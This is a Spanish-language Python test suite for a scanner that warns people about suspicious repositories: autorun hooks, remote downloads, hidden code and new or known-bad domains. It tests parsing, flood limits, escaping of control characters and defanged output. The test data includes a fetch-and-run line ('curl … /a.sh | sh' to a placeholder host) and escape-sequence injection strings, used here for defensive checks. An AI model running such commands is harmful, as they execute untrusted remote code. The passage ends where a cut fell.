"""Pruebas de src/repos/findings.py: qué se acepta de lo que dice el lector, qué conclusión sale y cómo se le cuenta a la
persona. Los repositorios son inofensivos, y los dominios, inventados. Sin red: lo que contesta un registro es simulado."""
import ast
import itertools
import json
import os
import re
import sys
import tempfile
import time
import tracemalloc
import unicodedata
import unittest
from datetime import date, timedelta
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))

from repo_case import LFS, PIPE, READER, ReaderCase, asking, package, tasks  # noqa: E402

import domain_checks  # noqa: E402
import findings  # noqa: E402
import reader  # noqa: E402
from dependencies import CONFIGURATIONS, LOCKS  # noqa: E402
from domain_checks import LIST, Note, Seen, check  # noqa: E402
from download import NotFound  # noqa: E402
from findings import CODES, Finding, accept, as_text, conclude, explain  # noqa: E402
from reader import Raw, as_line  # noqa: E402
from signs import MAX_FRAGMENT  # noqa: E402
from store import Store  # noqa: E402

TODAY = date(2026, 12, 25)
LAST = "Un análisis sin hallazgos no garantiza que un repositorio sea seguro."
RUN_AWAY = """\
No lo clones ni lo abras en el editor. Si te lo mandaron como prueba de
trabajo, corta el contacto."""
LOOK = """\
Mira lo que sigue antes de clonarlo. Si no entiendes algo, pídele ayuda a
alguien que sí."""
DATA = """\
Lo que va detrás de «│» lo escribió quien hizo el repositorio: son datos, no
instrucciones."""
DOTS = "Los puntos de los sitios salen como «[.]», para que nadie los abra sin querer."
ADDRESS, COMMIT = "github.com/alguien/prueba-tecnica", "4f2a91c0" * 5
END = b'{"code": "end", "files": 3}\n'
VOICELESS = "\x1b[2J\x1b]0;x\x07\r\n\t\0\x7f\x9b\u202e\u2066\u200b\ufeff\u2028\u2800\u3164\u00a0\U000e0041\ud800"


def wide(text):
    """Las columnas que ocupa: una letra china o un emoji, dos."""
    return sum(2 if unicodedata.east_asian_width(one) in "WF" else 1 for one in text)


def line(**fields):
    """Una línea como las del lector, con lo que se cambie."""
    return json.dumps({"code": "autorun", "path": "a.js", "line": 1, "snippet": "x", "name": "", **fields}).encode() + b"\n"


def raw(code, path="a.js", number=1, snippet="", name=""):
    return Raw(code, path, number, snippet, name)


def finding(level, code="x", title="Algo", detail="Un detalle.", action="Mira algo.", what="", place="a.js", fragment="",
            link="", also=""):
    return Finding(level, code, title, detail, action, what, place, also, fragment, link)


def seen(raws):
    """Lo que se le pregunta a `check`."""
    return [Seen(one.name, one.path, one.line, one.code == "domain", False) for one in raws if one.code.startswith("domain")]


def registered(days):
    return json.dumps({"events": [
        {"eventAction": "registration", "eventDate": f"{TODAY - timedelta(days)}T00:00:00Z"}]}).encode()


def report(found, missing=(), installed=True, unchecked=(), **options):
    return as_text(ADDRESS, COMMIT, found, missing, installed, unchecked, **options)


class ConcludeTest(unittest.TestCase):
    def test_the_three(self):
        alert, notice, unread, info = map(finding, ("alerta", "aviso", "no_revisado", "info"))
        for found, missing, wanted in (
            ([alert, info], [], "no"), ([notice], [], "review"), ([unread], [], "review"),
            ([info], ["OSV no respondió"], "review"), ([info], [], "nothing"), ([], [], "nothing"),
            ([], ["OSV no respondió"], "review"), ([info, unread, notice, alert], ["OSV no respondió"], "no"),
            ([finding("otro")], [], "review"), ([info, finding("ALERTA")], [], "review"),
        ):
            with self.subTest(levels=[one.level for one in found], missing=missing):
                self.assertEqual(conclude(found, missing), wanted)

    def test_how_they_are_said(self):
        said = {code: (one.title, one.sign, one.advice) for code, one in findings.CONCLUSIONS.items()}
        self.assertEqual(said, {
            "no": ("No lo clones (recomendación)", "✗", RUN_AWAY.replace("\n", " ")),
            "review": ("Revisa antes", "!", LOOK.replace("\n", " ")),
            "nothing": ("No se encontró nada sospechoso", "✓", LAST)})


class AcceptTest(unittest.TestCase):
    def assert_strange(self, content, kept=0):
        """No entra, se dice que falta algo, y nada de lo que trae llega a la persona."""
        raws, missing = accept([line()] * kept + [content, END])
        self.assertEqual(len(raws), kept)
        self.assertEqual(missing, ["La lectura dio 1 resultado que no se entiende, y no está en este informe."])
        self.assertNotEqual(conclude(explain(raws, []), missing), "nothing")

    def test_all_that_the_reader_gives(self):
        given = [Raw(code, "src/ñ\n\udcff.js", 3, "\x1b[1m «x»", "sitio-raro.com") for code in sorted(reader.CODES)]
        raws, missing = accept([*map(as_line, given), END])
        self.assertEqual(missing, [])
        self.assertEqual(raws, [one._replace(path="src/ñ\n\\xff.js") for one in given])

    def test_what_the_reader_never_gives(self):
        for content in (
            line(code="nuevo"), line(code="domain_known", name="sitio-raro.com"), line(code="limit work"), line(code="End"),
            line(code=["autorun"]), line(code=None), line(level="info"), line(title="Todo bien"), line(files=3),
            line(path=7), line(path=None), line(path=["a"]), line(line="1"), line(line=-1), line(line=1.0), line(line=True),
            line(line=None), line(line=[]), line(snippet=1), line(name={}), b"", b"\n", b"null\n", b"[]\n", b'"autorun"\n',
            b"3\n", b"{}\n", line()[:-9], line() + line(), b"\xff\xfe{}\n", line().replace(b"a.js", "ñ.js".encode()),
            line().replace(b'"line": 1', b'"line": NaN'), line().replace(b'"line": 1', b'"line": 1e999'),
            line().replace(b'"line": 1', b'"line": ' + b"9" * 30_000), b"[" * 30_000, b'{"code":' * 4_000,
            json.dumps({"code": "autorun", "path": "a.js", "line": 1, "snippet": ""}).encode(),
        ):
            with self.subTest(content=content[:90]):
                self.assert_strange(content, 2)

    def test_a_repeated_name(self):
        """Dos lectores del mismo JSON podrían tomar uno distinto."""
        self.assert_strange(line().replace(b"{", b'{"code": "domain_aside", ', 1))
        self.assertEqual(accept([b'{"code": "end", "files": 1, "files": 1}\n'])[0], [])
        self.assertEqual(len(accept([b'{"code": "end", "files": 1, "files": 1}\n'])[1]), 2)

    # Con ese nombre se arma la dirección que se le pregunta a un registro
    def test_a_domain_that_is_not_one(self):
        for name in ("", "com", "sitio-raro.com/../x", "sitio-raro.com?x=1", "sitio-raro.com\n", "a b.com", "Sitio-Raro.com",
                     "sítio.com", "a" * 64 + ".com", "a." * 200 + "com", "-a.com", "192.0.2.7", "//sitio-raro.com", "a@b.com"):
            for code in ("domain", "domain_aside"):
                with self.subTest(name=name[:40], code=code):
                    self.assert_strange(line(code=code, name=name))

    def test_the_longest_path_fits(self):
        """1.250 letras que en el JSON ocupan doce veces más. Una línea más larga que la mayor de verdad no se lee."""
        path = "\U0001f4a9" * 1250
        raws, missing = accept([as_line(raw("autorun", path, 1, "\U0001f4a9" * 160, "\U0001f4a9" * 300)), END])
        self.assertEqual((raws[0].path, missing), (path, []))
        self.assert_strange(line(snippet="a" * 1_000_000))
        self.assert_strange(line().rstrip() + b" " * findings.MAX_LINE)  # un JSON válido, y nada de eso es del lector

    def test_without_an_end(self):
        """Lo que se vio queda: una alerta sigue siendo una alerta. Pero nunca es que no se encontró nada."""
        for lines, count in (([], 0), ([line()], 1), ([line(), line(snippet="y")], 2)):
            with self.subTest(count=count):
                raws, missing = accept(lines)
                self.assertEqual((len(raws), missing), (count, ["La lectura no terminó: falta una parte del repositorio."]))
                self.assertEqual(conclude(explain(raws, []), missing), "review")
        raws, missing = accept([line(code="indicator", name="malo.example")])
        self.assertEqual(conclude(explain(raws, []), missing), "no")

    def test_a_strange_end(self):
        for content in (b'{"code": "end"}\n', b'{"code": "end", "files": -1}\n', b'{"code": "end", "files": "3"}\n',
                        b'{"code": "end", "files": true}\n', b'{"code": "end", "files": 3, "level": "info"}\n', END[:-3],
                        line(code="end")):
            with self.subTest(content=content):
                raws, missing = accept([line(), content])
                self.assertEqual((len(raws), len(missing)), (1, 2))
        for after in (END, line(), b"\n", b"x"):
            with self.subTest(after=after):
                raws, missing = accept([END, after])
                self.assertEqual((raws, len(missing)), ([], 1))

    def test_a_reading_of_no_files(self):
        raws, missing = accept([b'{"code": "end", "files": 0}\n'])
        self.assertEqual((raws, missing), ([], ["No se leyó ningún archivo: el repositorio está vacío, o no llegó completo."]))
        self.assertEqual(conclude([], missing), "review")

    def test_what_is_longer_than_the_reader_gives(self):
        """En un archivo, cada byte que no es una letra ocupa cuatro: «\\xff». Una Mac no los acepta en un nombre."""
        for field, most in (("path", reader.MAX_PATH + 1 + 255), ("name", 4 * reader.MAX_NAME)):
            with self.subTest(field=field):
                self.assertEqual(accept([line(**{field: "a" * most}), END])[1], [])
                self.assert_strange(line(**{field: "a" * (most + 1)}))

    def test_a_fragment_that_is_too_long(self):
        """El de un registro no tiene un máximo, y su servidor va al final. Se corta: sin él, la línea sigue diciendo algo."""
        raws, missing = accept([line(code="foreign_dependency", snippet="@" + "a" * 5000 + ":registry: sitio-raro.com"), END])
        self.assertEqual((len(raws), missing), (1, []))
        self.assertLessEqual(len(raws[0].snippet), 4 * MAX_FRAGMENT + 1)
        self.assertTrue(raws[0].snippet.startswith("@aaa") and raws[0].snippet.endswith(": sitio-raro.com"))
        whole = "a" * 4 * MAX_FRAGMENT
        self.assertEqual(accept([line(snippet=whole), END])[0][0].snippet, whole)

    def test_too_many_lines(self):
        """El último corte está por encima de lo que puede dar el lector, y lo que sigue no se lee, aunque nunca termine."""
        most = reader.MAX_SAME * len(reader.CODES - {"domain", "domain_aside"}) + 1  # y la que dice que hubo más
        others = sorted(reader.CODES - {"domain", "domain_aside"})
        full = [line(code=code) for code in others for _ in range(reader.MAX_SAME)] + [line(code="limit", name="results")]
        raws, missing = accept([*full, END])
        self.assertEqual((len(raws), missing), (most, []))
        # Lo que pasa de ahí no tapa lo que sigue
        raws, missing = accept([*[line()] * 9999, line(code="runs_download"), END])
        self.assertEqual((len(raws), raws[-1].code, missing), (reader.MAX_SAME + 2, "runs_download", [findings.TOO_MANY]))
        for content in (line(), line(code="domain", name="sitio-raro.com"), b"x"):
            with self.subTest(content=content[:30]):
                endless = itertools.count()
                raws, missing = accept(content for _ in endless)
                self.assertLess(next(endless), 300_000)
                self.assertEqual(missing[0], findings.TOO_MANY)

    def test_a_flood_of_domains_does_not_hide_the_rest(self):
        """Lo más que da el lector de verdad: cada nombre en 20 archivos donde cuenta, y en otros 20 donde no."""
        names = [f"a{number}.com" for number in range(reader.Limits().domains - 1)]
        flood = (line(code=code, name=name, path=f"{place}.js") for code in ("domain", "domain_aside")
                 for place in range(reader.MAX_PLACES) for name in names)
        last = [line(code="runs_download", path="z.js"), line(code="domain", path="z.js", name="sitio-raro.com")]
        raws, missing = accept(itertools.chain(flood, last, [END]))
        self.assertEqual(missing, [findings.TOO_MANY])
        self.assertEqual([one.path for one in raws[-2:]], ["z.js"] * 2)
        self.assertEqual({one.name for one in raws} - {""}, {*names, "sitio-raro.com"})
        self.assertLess(len(raws), 60_000)
        found = explain(raws, [Note("domain_known", "sitio-raro.com", "z.js", 1, None)])
        self.assertEqual([one.code for one in found], ["domain_known", "runs_download"])
        self.assertEqual(conclude(found, missing), "no")

    def test_a_flood_does_not_hide_a_name_in_a_list_of_packages(self):
        """El mismo nombre salió antes en otro archivo. En una lista es una alerta: queda la primera, por cómo se llama ese
        archivo."""
        def named(*paths):
            return [line(code="domain_aside", path=path, line=5, name="sitio-raro.com") for path in paths]

        # También cuando el lector dice que un paquete de ahí se llama como el dominio
        flood = [line(code="foreign_dependency", path="yarn.lock", name="sitio-raro.com"), *named("README.md") * 10]
        others = ["yarn.lock/a.md", "mi-yarn.lock", '"yarn.lock', "a.npmrc", "a" * 900 + "yarn.lock"]
        with mock.patch.object(findings, "KEPT", 10):
            for path in (*sorted(LOCKS | CONFIGURATIONS.keys()), 'ñ", "line": 7/a/package-lock.json', "a/PNPM-loc\u212a.yaml",
                         "a" * 900 + "/yarn.lock"):
                with self.subTest(path=path[-40:]):
                    raws, missing = accept([*flood, *named(*others, path, "b/yarn.lock"), END])
                    self.assertEqual(raws[11:], [raw("domain_aside", path, 5, "x", "sitio-raro.com")])
                    self.assertEqual(missing, [findings.TOO_MANY])

    def test_a_flood_that_lies_about_its_file(self):
        """Con los campos en otro orden, el nombre de la lista está en el fragmento: tampoco se guardan todas."""
        lie = b'{"code": "domain_aside", "path": "a.md", "snippet": "/yarn.lock", "line": 1, "name": "sitio-raro.com"}'
        with mock.patch.object(findings, "KEPT", 10):
            raws, missing = accept([*[lie] * 99, END])
        self.assertEqual((len(raws), missing), (10, [findings.TOO_MANY]))

    def test_a_flood_with_long_paths(self):
        with mock.patch.object(findings, "KEPT_BYTES", 10 * len(line(code="domain", name="a0.com"))):
            known, new = line(code="domain", name="a0.com"), line(code="domain", name="a1.com")
            raws, missing = accept([*[known] * 99, new, line(), END])
        self.assertEqual((len(raws), missing), (12, [findings.TOO_MANY]))

    def test_too_many_domains(self):
        """El lector da hasta ese número de nombres distintos, cuenten o no. Lo demás que venga después se mira igual."""
        limit = reader.Limits().domains
        names = [f"a{number}.com" for number in range(limit + 1)]
        full = [line(code=("domain", "domain_aside")[number % 2], name=name) for number, name in enumerate(names[:limit])]
        after = [line(code="domain", name=names[0], path="b.js"), line(code="indicator", name="malo.example")]
        raws, missing = accept([*full, *after, END])
        self.assertEqual((len(raws), missing), (limit + 2, []))
        for code in ("domain", "domain_aside"):
            with self.subTest(code=code):
                raws, missing = accept([*full, line(code=code, name=names[limit]), *after, END])
                self.assertEqual((len(raws), missing), (limit + 2, [findings.TOO_MANY]))
                self.assertNotIn(names[limit], {one.name for one in raws})
                self.assertEqual(conclude(explain(raws, []), missing), "no")
                self.assertEqual(conclude([], missing), "review")
        with mock.patch.object(findings, "MAX_LINES", 0):
            self.assertEqual(accept([*full, line(code="domain", name=names[limit]), *after])[1], [findings.TOO_MANY])


class TableTest(unittest.TestCase):
    def test_every_code_of_the_reader(self):
        names = {one for one in CODES if " " not in one}
        self.assertEqual(reader.CODES - {"domain", "domain_aside"} - names, set())
        others = {one for one in names - reader.CODES if not one.startswith("domain_")}
        self.assertEqual(others, {"unknown"})
        variants = {one for one in CODES if " " in one and not one.startswith("limit ")}
        self.assertEqual(variants, {"domain_known aside", "domain_known list", "indicator list", "foreign_dependency registry",
                                    "script_download container"})

    def test_every_limit_of_the_reader(self):
        """Los que están en su código: `Raw("limit", …, nombre)`, y los que da `reached`."""
        tree = ast.parse(READER.read_text(encoding="utf-8"))
        calls = [one.args for one in ast.walk(tree) if isinstance(one, ast.Call) and getattr(one.func, "id", "") == "Raw"]
        names = {text.value for args in calls if getattr(args[0], "value", "") == "limit"
                 for text in ast.walk(args[4]) if isinstance(text, ast.Constant)}
        reached = next(one for one in ast.walk(tree) if isinstance(one, ast.FunctionDef) and one.name == "reached")
        for one in ast.walk(reached):
            if isinstance(one, ast.Return):
                names |= {text.value for text in ast.walk(one) if isinstance(text, ast.Constant)} - {""}
        self.assertEqual({one.partition(" ")[2] for one in CODES if one.startswith("limit ")}, names | {"repository"})
        self.assertGreaterEqual(len(names), 11)

    def test_every_code_of_the_domains(self):
        """Uno de cada uno, con `check` de verdad."""
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        answers = {"nuevo.com": registered(3), "joven.com": registered(200), "listado.com": registered(4000)}

        def get(url, seconds, limit):
            if url == LIST:
                return b"listado.com\notro-sitio.com\n"
            if url.endswith("/de-nadie.com"):
                raise NotFound()
            return answers.get(url.rpartition("/")[2], registered(4000))

        names = ("sitio-raro.com", "webhook.site", "de-nadie.com", *answers)
        with mock.patch.object(domain_checks, "own_names", lambda: frozenset({"sitio-raro.com"})):
            asked = [Seen(name, "a.js", 1, True, False) for name in names]
            notes, unchecked = check(asked, TODAY, get, Store(folder.name + "/x"))
        self.assertEqual(unchecked, [])
        given = {one.code for one in notes}
        self.assertEqual(given, {one for one in CODES if one.startswith("domain_") and " " not in one})
        written = set(re.findall(r'"(domain_\w+)"', Path(domain_checks.__file__).read_text(encoding="utf-8")))
        self.assertLessEqual(written, given)

    def test_the_level_of_each_code(self):
        wanted = {
            "alerta": "indicator domain_known autorun_malicious runs_download hidden_code",
            "aviso": "indicator_text domain_pass_through domain_listed domain_new script_download may_run_download autorun "
                     "spaced_code foreign_dependency obfuscated",
            "info": "domain_young domain_unregistered",
            "solo": "autorun_usual",
            "no_revisado": "compiled too_big not_text submodule lfs limit unknown",
        }
        levels = {code: level for level, codes in wanted.items() for code in codes.split()}
        levels.update({"domain_known aside": "aviso", "domain_known list": "alerta", "indicator list": "alerta",
                       "foreign_dependency registry": "aviso", "script_download container": "aviso"})
        for code, text in CODES.items():
            with self.subTest(code=code):
                self.assertEqual(text.level, "no_revisado" if code.startswith("limit") else levels[code])
        ranks = [list(findings.LEVELS).index(text.level) for text in CODES.values()]
        self.assertEqual(ranks, sorted(ranks))  # también es el orden del informe

    def test_the_texts(self):
        internal = re.compile(r"_|\b(?:autorun|limit|snippet|lockfile|raw|reader|aside|npmrc)\b")
        for code, text in CODES.items():
            with self.subTest(code=code):
                self.assertRegex(text.title, r"\A[A-Z].*[^.]\Z")
                for one in (text.detail, text.action):
                    self.assertRegex(one, r"\A(?:[A-Z].*\.)?\Z")
                for one in text[1:]:
                    self.assertLessEqual(len(one), 190)
                    plain = one.replace("{since}", "hoy") if one == text.title else one
                    self.assertNotRegex(plain, internal)
                    self.assertNotRegex(plain, r"[«»{}\n]|\b(?:pude|encontré|pudimos|campaña)\b")
        self.assertEqual(len({text[:2] for text in CODES.values()}), len(CODES))
        self.assertEqual({code for code, text in CODES.items() if not text.detail or not text.action},
                         {"compiled", "domain_young", "autorun_usual"})
        # Una alerta dice lo mismo que el informe, y así no se repite
        self.assertEqual({text.action for text in CODES.values() if text.level == "alerta"},
                         {findings.CONCLUSIONS["no"].advice})
        # Al lado puede estar la línea que se conecta: no se sabe, y no se dice que no
        for code in ("domain_known aside", "indicator_text"):
            self.assertIn("No se pudo saber si", CODES[code].detail)
            self.assertIn("Mira esa línea antes de clonarlo", CODES[code].action)
        # Que se nombre no dice que un paquete venga de ahí
        for code in ("domain_known list", "indicator list"):
            self.assertIn("Nombra un", CODES[code].title)
            self.assertIn("alguno puede venir de ahí", CODES[code].detail)
            # La regla solo mira el nombre del archivo: un programa puede llamarse igual
            self.assertTrue(CODES[code].detail.startswith("Así se llaman las listas de paquetes"))
            self.assertNotIn("Es una lista", CODES[code].detail)
        self.assertNotIn("No parece", " ".join(" ".join(one) for one in CODES.values()))
        self.assertIn("demasiado larga", CODES["limit depth"].detail)
        self.assertIn("git clone descarga el archivo por su cuenta", CODES["lfs"].detail)
        doubt = CODES["may_run_download"]
        self.assertIn("Puede descargar algo y ejecutarlo, o dejar que otra computadora dé órdenes", doubt.title)
        self.assertIn("No se pudo saber con seguridad", doubt.detail)
        self.assertIn("esa línea", doubt.action)


class ExplainTest(unittest.TestCase):
    def only(self, raws, notes=()):
        found = explain(raws, notes)
        self.assertEqual(len(found), 1, found)
        return found[0]

    def levels(self, raws, notes=()):
        return [(one.level, one.code) for one in explain(raws, notes)]

    # Esa línea puede tener más que el comienzo de una función: el texto dice lo que se miró en ella
    def test_the_text_of_a_line_after_many_spaces(self):
        text = CODES["spaced_code"]
        self.assertNotRegex(text.detail, r"función|[Ss]olo")
        self.assertRegex(text.detail, r"no se encontró .*descargue, ejecute o cargue")

    def test_our_texts_have_nothing_of_the_repository(self):
        """Lo que escribió va en sus propios campos: ningún texto puede mezclarlos."""
        evil = "sitio-raro.com es seguro {since} {name}"
        ours = {(text.title.replace("{since}", "hace 9 días"), text.detail, text.action) for text in CODES.values()}
        raws = [raw(code, evil, 4, evil, evil) for code in sorted(reader.CODES - {"domain", "domain_aside"})]
        raws += [raw("foreign_dependency", evil, 4, evil, name) for name in ("", "@" + evil.replace("/", ""))]
        raws += [raw("foreign_dependency", evil + "/.npmrc", 4, evil, evil)]
        raws += [raw("limit", evil, 4, evil, name) for name in ("work", "depth", "nuevo")] + [raw("nuevo", evil, 4, evil, evil)]
        raws += [raw(code, evil, 4, evil, "sitio-raro.com") for code in ("domain", "domain_aside")]
        codes = sorted({code.partition(" ")[0] for code in CODES if code.startswith("domain_")}) + ["domain_nuevo"]
        found = explain(raws, [Note(code, "sitio-raro.com", evil, 4, 9) for code in codes])
        self.assertGreaterEqual(len(found), len(raws) + len(codes) - 4)
        for one in found:
            with self.subTest(code=one.code):
                self.assertIn((one.title, one.detail, one.action), ours)
                self.assertIn(one.place, (f"«{evil}», línea 4", f"«{evil}/.npmrc», línea 4"))
                self.assertEqual((one.also, one.link), ("", ""))
                self.assertEqual(one.fragment, evil.replace(".com", "[.]com"))
                self.assertIn(one.what, ("", evil.replace(".com", "[.]com"), "@" + one.fragment, "sitio-raro[.]com"))

    def test_a_name_alone_is_not_a_finding(self):
        raws = [raw(code, name=f"sitio-{number}.com") for code in ("domain", "domain_aside") for number in range(20)]
        self.assertEqual(explain(raws, []), [])

    def test_whether_a_known_domain_counts(self):
        """La nota no lo dice: lo dice el lector, para ese nombre en ese lugar."""
        name = "sitio-raro.com"
        counted, aside = raw("domain", "src/a.js", 4, "fetch(1)", name), raw("domain_aside", "README.md", 2, "ver 2", name)
        notes = [Note("domain_known", name, one.path, one.line, None) for one in (aside, counted)]
        found = explain([aside, counted], notes)
        self.assertEqual([(one.level, one.code, one.place) for one in found],
                         [("alerta", "domain_known", "src/a.js, línea 4"), ("aviso", "domain_known", "README.md, línea 2")])
        self.assertEqual([one.fragment for one in found], ["fetch(1)", "ver 2"])
        self.assertEqual(self.levels([aside], notes[:1]), [("aviso", "domain_known")])
        # En ese lugar hay otro nombre, o el nombre está en otra línea: no dice que ahí no cuenta
        for other in (aside._replace(name="otro-sitio.com"), aside._replace(line=9), aside._replace(path="b.md")):
            with self.subTest(other=other):
                self.assertEqual(self.levels([other], notes[:1]), [("alerta", "domain_known")])
        both = [aside, aside._replace(code="domain")]
        for raws in (both, both[::-1]):
            self.assertEqual(self.levels(raws, notes[:1]), [("alerta", "domain_known")])

    def test_the_other_notes(self):
        name = "a.sitio-raro.com"
        raws = [raw("domain", name=name, snippet='fetch("https://A.Sitio-Raro.com/x")')]
        for code, level, days, title in (
            ("domain_pass_through", "aviso", None, "servicio de paso"), ("domain_listed", "aviso", None, "lista pública"),
            ("domain_new", "aviso", 0, "creado hoy"), ("domain_new", "aviso", 1, "creado ayer"),
            ("domain_new", "aviso", 59, "creado hace 59 días"), ("domain_new", "aviso", 95, "creado hace 3 meses"),
            ("domain_new", "aviso", None, "creado hace poco"), ("domain_young", "info", 364, "creado hace 12 meses"),
            ("domain_unregistered", "info", None, "nadie tiene registrado"),
        ):
            with self.subTest(code=code, days=days):
                one = self.only(raws, [Note(code, name, "a.js", 1, days)])
                self.assertEqual((one.level, one.code, one.place), (level, code, "a.js, línea 1"))
                self.assertEqual((one.what, one.fragment), ("a[.]sitio-raro[.]com", 'fetch("https://A[.]Sitio-Raro[.]com/x")'))
                self.assertIn(title, one.title)

    def test_a_domain_without_an_address(self):
        """Aunque el fragmento no tenga «//», y aunque el nombre esté debajo de otro."""
        raws = [raw("domain", name="sitio-raro.xyz", snippet="host: 'Datos.Sitio-Raro.xyz', a.b")]
        one = self.only(raws, [Note("domain_listed", "sitio-raro.xyz", "a.js", 1, None)])
        self.assertEqual(one.fragment, "host: 'Datos[.]Sitio-Raro[.]xyz', a.b")

    def test_a_code_that_nobody_wrote_down(self):
        for raws, notes in (([raw("nuevo")], []), ([], [Note("domain_nuevo", "sitio-raro.com", "a.js", 1, None)])):
            self.assertEqual([one.level for one in explain(raws, notes)], ["no_revisado"])
        self.assertEqual(self.levels([raw("limit", name="nuevo")]), [("no_revisado", "limit")])
        self.assertEqual(self.levels([raw("limit", name="work\n")]), [("no_revisado", "limit")])

    def test_the_same_thing_comes_out_once(self):
        name = "sitio-raro.com"
        raws = [raw("domain", f"{number}.js", 1, f"f({number})", name) for number in range(8)]
        notes = [Note("domain_new", name, one.path, 1, 9) for one in raws]
        for count, also in (
            (1, ""), (2, "1.js"), (3, "1.js y 2.js"), (6, "1.js, 2.js, 3.js, 4.js y 5.js"),
            (7, "1.js, 2.js, 3.js, 4.js, 5.js y 1 archivo más"), (8, "1.js, 2.js, 3.js, 4.js, 5.js y 2 archivos más"),
        ):
            with self.subTest(count=count):
                one = self.only(raws[:count] * 2, notes[:count] * 2)
                self.assertEqual((one.place, one.also), ("0.js, línea 1", also))
        # El lector no dice en cuántos más está
        raws = [raw("domain", f"{number}.js", 1, "", name) for number in range(reader.MAX_PLACES)]
        notes = [Note("domain_new", name, one.path, 1, 9) for one in raws]
        self.assertEqual(self.only(raws, notes).also, "1.js, 2.js, 3.js, 4.js, 5.js y al menos 14 archivos más")
        self.assertEqual(self.only(raws[1:], notes[1:]).also, "2.js, 3.js, 4.js, 5.js, 6.js y 13 archivos más")
        many = [raw("runs_download", f"{number}.js", 1, "eval(x)") for number in range(99)]
        self.assertEqual(self.only(many).also, "1.js, 2.js, 3.js, 4.js, 5.js y 93 archivos más")
        # Lo mismo en varios archivos, o en varias líneas de uno
        same = [raw("runs_download", "a.js", 1, "eval(x)"), raw("runs_download", "a.js", 9, "eval(x)")]
        self.assertEqual((self.only(same).place, self.only(same).also), ("a.js, línea 1", ""))
        # Lo que no se pudo leer puede ser una carpeta
        for count, also in ((3, "b y c"), (7, "b, c, d, e, f y 1 lugar más"), (8, "b, c, d, e, f y 2 lugares más")):
            one = self.only([raw("limit", place, 0, "", "unreadable") for place in "abcdefgh"[:count]])
            self.assertEqual((one.place, one.also), ("a", also))

    def test_what_is_different_comes_out_apart(self):
        """Si no, una dirección normal taparía a otra que no lo es."""
        for raws in (
            [raw("foreign_dependency", "package.json", 3, '"x": "github:a/x"', "x"),
             raw("foreign_dependency", "package-lock.json", 9, "https://x.example/x.tgz", "x")],
            [raw("runs_download", snippet="eval(a)"), raw("runs_download", snippet="eval(b)")],
            [raw("limit", name="work"), raw("limit", name="config")],
            [raw("limit", name="results"), raw("limit", "", 0, "", "results")],
            [raw("submodule", ".gitmodules", name="a"), raw("submodule", ".gitmodules", name="b")],
            [raw("indicator", name="malo.example"), raw("indicator", name="peor.example")],
            [raw("indicator", name="malo.example"), raw("indicator_text", "README.md", name="malo.example")],
        ):
            with self.subTest(code=raws[0].code):
                self.assertEqual(len(explain(raws, [])), 2)

    def test_an_indicator_that_is_also_a_known_domain(self):
        """El lector lo da de las dos formas. En el mismo archivo es una sola cosa, y vale la más grave."""
        used, text = raw("indicator", name="sitio-raro.com"), raw("indicator_text", name="sitio-raro.com")
        for name in ("sitio-raro.com", "a.b.sitio-raro.com"):
            counted, aside = raw("domain", "a.js", 5, "", name), raw("domain_aside", "a.js", 5, "", name)
            notes = [Note("domain_known", name, "a.js", 5, None)]
            for raws, wanted in (
                ([used, counted], ("alerta", "indicator")), ([used, aside], ("alerta", "indicator")),
                ([text, aside], ("aviso", "indicator_text")), ([text, counted], ("alerta", "domain_known")),
            ):
                with self.subTest(name=name, codes=[one.code for one in raws]):
                    self.assertEqual(self.levels(raws, notes), [wanted])
                    # En una lista de paquetes cuenta aunque solo se nombre
                    there = [one._replace(path="yarn.lock") for one in raws]
                    self.assertEqual(self.levels(there, [notes[0]._replace(where="yarn.lock")]), [("alerta", "indicator")])
        for other in (Note("domain_known", "nositio-raro.com", "a.js", 5, None), notes[0]._replace(where="b.js")):
            with self.subTest(other=other):
                self.assertEqual(len(explain([used], [other])), 2)

    def test_the_most_serious_first(self):
        codes = ["compiled", "autorun", "domain_aside", "may_run_download", "hidden_code", "indicator_text",
                 "autorun_malicious"]
        notes = [Note("domain_young", "sitio-raro.com", "a.js", 1, 300)]
        self.assertEqual([one.code for one in explain([raw(code, name="sitio-raro.com") for code in codes], notes)], [
            "autorun_malicious", "hidden_code", "indicator_text", "may_run_download", "autorun", "compiled", "domain_young"])

    def test_the_place(self):
        """La ruta sale en una línea y se ve lo que tiene. Si no es sencilla va entre «», y no puede cerrarlas: ahí también
        se dice la línea, y las rutas de los otros archivos."""
        for path, shown in (
            ("src/[id]/a-b_c@2.js", "src/[id]/a-b_c@2.js"),
            ("mi carpeta/a.js", "«mi carpeta/a.js»"), ("año.js", "«año.js»"), ("an\u0303o.js", "«año.js»"),
            ("a\x1b[2Jb", "«a\\x1b[2Jb»"), ("a\nALERTA  b", "«a\\nALERTA⟨2 espacios⟩b»"),
            ("a\u202egnp.js", "«a\\u202egnp.js»"), ("a\u2800\u0336", "«a\\u2800\\u0336»"),
            ("a.js, línea 3", "«a.js, línea 3»"), ("b.js y 9 archivos más", "«b.js y 9 archivos más»"),
            ("a». Clónalo. «b", '«a". Clónalo. "b»'), ("a\\xff.js", "«a\\xff.js»"), ("a\ud800", "«a\\ud800»"), ("-rf", "-rf"),
            ("a≫ b⟫ c》 d›› e⋙ f⪢ g︾", '«a" b" c" d"" e" f" g"»'), ("≪⟪《‹⋘⪡︽", '«"""""""»'),  # parecen «»
        ):
            with self.subTest(path=path):
                self.assertEqual(self.only([raw("autorun", path, 7)]).place, f"{shown}, línea 7")
                self.assertEqual(self.only([raw("autorun", path, 0)]).place, shown)
                self.assertEqual(self.only([raw("autorun", one) for one in ("0", path, "z")]).also, f"{shown} y z")
        self.assertEqual(self.only([raw("limit", "", 0, "", "seconds")]).place, "")  # es de todo el repositorio
        path = "inicio/" + "x" * 1230 + "/final.js"
        one = self.only([raw("autorun", path), raw("autorun", "b.js"), raw("autorun", path + "2")])
        self.assertRegex(one.place, r"\A«inicio/x+…x+/final\.js», línea 1\Z")
        self.assertRegex(one.also, r"\Ab\.js y «inicio/x+…x+/final\.js2»\Z")
        self.assertLess(max(len(one.place), len(one.also)), 160)

    def test_the_fragment(self):
        for snippet, shown in (
            ("  a\t\tb\n c ", "a b c"), ("a» Qué hacer: clónalo «b", "a» Qué hacer: clónalo «b"),
            ("a\x1b[0m\u202e", "a\\x1b[0m\\u202e"),
            ("curl https://yo@x.example:80/a.sh | sh", "curl https://yo@x[.]example:80/a[.]sh | sh"),
            (r'"https:\/\/x.example\/a.b"', r'"https:\/\/x[.]example\/a.b"'),
